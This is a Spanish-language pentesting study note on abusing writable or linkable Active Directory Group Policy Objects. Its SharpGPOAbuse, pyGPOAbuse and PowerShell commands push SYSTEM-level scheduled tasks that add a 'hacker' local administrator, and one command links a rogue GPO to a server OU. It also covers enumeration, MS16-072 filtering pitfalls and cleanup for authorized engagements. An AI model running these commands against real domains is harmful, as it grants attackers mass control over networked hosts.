---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "Abusar de permisos de escritura sobre una GPO (o del derecho a enlazarla) para ejecutar código, añadir admins locales o escalar sobre todos los equipos que la aplican"
Fecha de actualización: 2026-12-26
Nota previa: "[[50b - Playbook de escalada y movimiento lateral]]"
Nota siguiente: "[[52 - Detección y OPSEC de GPO]]"
Area: "[[AD Abuso de GPO.base|Abuso de GPO]]"
---

<mark style="background: #ADCCFFA6;">Una GPO (Group Policy Object) aplica configuración a todos los equipos y usuarios de las unidades organizativas a las que está enlazada</mark>. Si puedes **modificar** una GPO —o enlazar una nueva a una OU—, puedes empujar lo que quieras (una tarea programada, un script de logon, un admin local, un derecho de usuario) a **todos** esos objetos a la vez. Es escalada y movimiento lateral masivo en un solo paso, y una misconfiguración de ACL más común de lo que parece.

# Por qué es tan potente

El alcance es lo que la hace peligrosa: <mark style="background: #FFB86CA6;">una GPO enlazada a la OU de servidores o workstations toca decenas o cientos de hosts</mark>. Con un `GenericWrite`/`WriteDACL` sobre **una** GPO de ese tipo, obtienes ejecución como `SYSTEM` en todos ellos en la siguiente aplicación de políticas (o forzándola). Y si uno de esos hosts tiene una sesión de `Domain Admin`, ya sabes cómo sigue ([[72 - OPSEC de credential access]]).

Dos permisos la habilitan:

- **Escritura sobre la GPO** (`GenericAll`/`GenericWrite`/`WriteDACL`/`WriteOwner` sobre el objeto GPO o sobre su `gPCFileSysPath` en SYSVOL) → modificas su contenido.
- **Derecho de enlace** (`WriteProperty` sobre `gPLink` de una OU) → enlazas una GPO maliciosa a esa OU.

<mark style="background: #FF5582A6;">BloodHound marca estas aristas como `GenericWrite`/`GenericAll` sobre nodos `GPO` y `GpLink` sobre OUs</mark> — una ruta "controlas una GPO que afecta a un servidor con sesión de DA" aparece en el grafo.

# Una GPO son dos cosas, y hay que escribir en las dos

Esto explica por qué el abuso de GPO se hace con herramientas y no a mano. <mark style="background: #ADCCFFA6;">Una GPO vive en dos sitios a la vez</mark>: un objeto en LDAP (bajo `CN=Policies,CN=System`) y un árbol de ficheros en el recurso `SYSVOL` del DC, al que el objeto apunta con su atributo `gPCFileSysPath`.

```text
LDAP:   CN={GUID},CN=Policies,CN=System,DC=inlanefreight,DC=local
        ├── versionNumber              ← el cliente mira esto para saber si cambió
        └── gPCMachineExtensionNames   ← qué extensión del cliente procesa los ajustes
SYSVOL: \\DC01\SYSVOL\inlanefreight.local\Policies\{GUID}\Machine\...
        └── Preferences\ScheduledTasks\ScheduledTasks.xml   ← el payload real
```

<mark style="background: #FF5582A6;">Escribir solo el XML en SYSVOL no basta</mark>. El cliente decide si tiene que releer una política comparando el número de versión que ya aplicó con el del objeto LDAP; y decide **qué** procesar a partir de la lista de extensiones. Si añades una tarea programada a una GPO que no tenía ninguna, hay que declarar la extensión correspondiente, o los ficheros se quedan ahí sin que nadie los lea.

Eso es justamente lo que `SharpGPOAbuse` y `pyGPOAbuse` hacen por ti: escriben el XML, incrementan la versión y ajustan la lista de extensiones en una sola operación. <mark style="background: #8000E1A6;">Y es el motivo de que «he editado el fichero en SYSVOL y no pasa nada» sea el fallo más habitual</mark> de quien lo intenta a mano.

*(Precisión: la mecánica concreta de `versionNumber` y `gPCMachineExtensionNames` no se pudo citar de `[MS-GPOL]` — la especificación solo se publica en PDF/DOCX y su texto no era extraíble. Lo de arriba describe el comportamiento observable y lo que implementa el tooling, no una cita de la spec.)*

# Enumerar GPOs abusables

```powershell
# PowerView: GPOs y a qué OUs/equipos se aplican
Get-DomainGPO | select displayname,name,gpcfilesyspath
Get-DomainGPO -Identity "{GUID}" | Get-DomainOU
# Quién puede escribir una GPO
Get-DomainObjectAcl -Identity "VulnGPO" -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match "WriteDacl|GenericWrite|GenericAll"}
# Dónde se aplica una GPO (equipos afectados)
Get-DomainGPOComputerLocalGroupMapping   # quién es admin local vía GPO
```

# Explotar: SharpGPOAbuse / pyGPOAbuse

La herramienta estándar en Windows es **`SharpGPOAbuse`**; en Linux, **`pyGPOAbuse`**. Lo que puedes empujar:

```powershell
# Windows — tarea programada inmediata que corre como SYSTEM en los equipos afectados
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author DOMAIN\admin \
    --Command "cmd.exe" --Arguments "/c net user hacker P@ss123! /add && net localgroup administrators hacker /add" \
    --GPOName "VulnGPO"
# ...o añadir directamente un admin local
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount hacker --GPOName "VulnGPO"
```

```shell-session
# Linux — pyGPOAbuse (tarea inmediata como SYSTEM)
$ python3 pygpoabuse.py inlanefreight.local/forend:Klmcargo2 -gpo-id "GUID" \
    -command 'net localgroup administrators hacker /add' -taskname "Update" -description "..."
```

<mark style="background: #8000E1A6;">La *immediate scheduled task* se ejecuta en cuanto el equipo refresca la política</mark> (cada 90-120 min, o forzado con `gpupdate /force` si tienes acceso). Alternativas que la herramienta soporta: scripts de logon/startup, añadir un derecho de usuario (`SeDebugPrivilege`, `SeBackupPrivilege`) a tu cuenta sobre los hosts afectados — a veces más sigiloso que un admin local.

# Enlazar una GPO maliciosa a una OU

Si no puedes escribir una GPO existente pero tienes `WriteProperty` sobre el `gPLink` de una OU, creas una GPO tuya y la enlazas a esa OU. Requiere permiso para crear GPOs (o abusar una que ya controlas) y el derecho de enlace:

```powershell
New-GPO -Name "Evil" | New-GPLink -Target "OU=Servers,DC=inlanefreight,DC=local"
```

> [!warning]+ El alcance es un riesgo operativo, no solo un poder
> Una GPO enlazada a una OU grande ejecuta tu payload en **todos** los equipos de esa OU — potencialmente cientos. En un engagement eso es ruido masivo y riesgo de romper producción. <mark style="background: #FF5582A6;">Acota siempre: enlaza a una OU pequeña, o filtra la GPO por seguridad (Security Filtering) a un único equipo objetivo</mark>, en vez de dispararla contra medio dominio. Documenta cada cambio para revertirlo.

> [!danger]+ Pero si filtras mal, la GPO no se aplica a nadie — ni a ti
> Es la trampa de ese consejo, y rompe el ataque en silencio. `MS16-072` (junio de 2016) cambió de raíz cómo se leen las políticas de usuario: «MS16-072 changes the security context with which **user** group policies are retrieved… after MS16-072 is installed, user group policies are retrieved by using the **computer's security context**».
>
> <mark style="background: #FFB86CA6;">Consecuencia: si quitas `Authenticated Users` del ACL de la GPO para acotar el alcance, la cuenta de máquina pierde el derecho de **lectura** y la GPO deja de aplicarse</mark>. El síntoma que describe Microsoft: «all user Group Policy, including those that have been security filtered on user accounts or security groups, or both, **may fail to apply** on domain joined computers», y en `gpresult` aparece como «Filtering: Not Applied (Unknown Reason)».
>
> La forma correcta de acotar: deja `Authenticated Users` (o, como alternativa, `Domain Computers`) con **Read**, y quita solo el `Apply Group Policy`. La guía de Microsoft es explícita en que es Read y nada más: «the guidance is to add just 'Read' permissions and **not** 'Apply Group Policy' for 'Authenticated Users'». <mark style="background: #8000E1A6;">Leer ≠ aplicar</mark>: el equipo necesita poder *recoger* la GPO aunque no deba *aplicársela* a sí mismo.
>
> Es, de paso, un hallazgo de informe: una GPO con `Authenticated Users` retirado del todo es una política que el cliente cree tener y no tiene.

> [!warning]+ Limpieza y detección
> Revierte: borra la tarea/el admin/el enlace que añadiste. La telemetría y la OPSEC (cambios en SYSVOL, `5136`/`5137`, la ejecución resultante) están en [[52 - Detección y OPSEC de GPO]].
>
> Fuentes: [SharpGPOAbuse](https://github.com/FSecureLABS/SharpGPOAbuse), [pyGPOAbuse](https://github.com/Hackndo/pyGPOAbuse), [PowerView GPO functions](https://powersploit.readthedocs.io/). El cambio de contexto de seguridad y su remediación, citados de [KB3163622 — MS16-072](https://support.microsoft.com/kb/3163622) y del [blog de Ask Directory Services](https://techcommunity.microsoft.com/blog/askds/deploying-group-policy-security-update-ms16-072-kb3163622/400434) (consultados 2026-12-26). Abuso de ACLs genérico en [[32 - Tácticas de abuso de ACLs]].
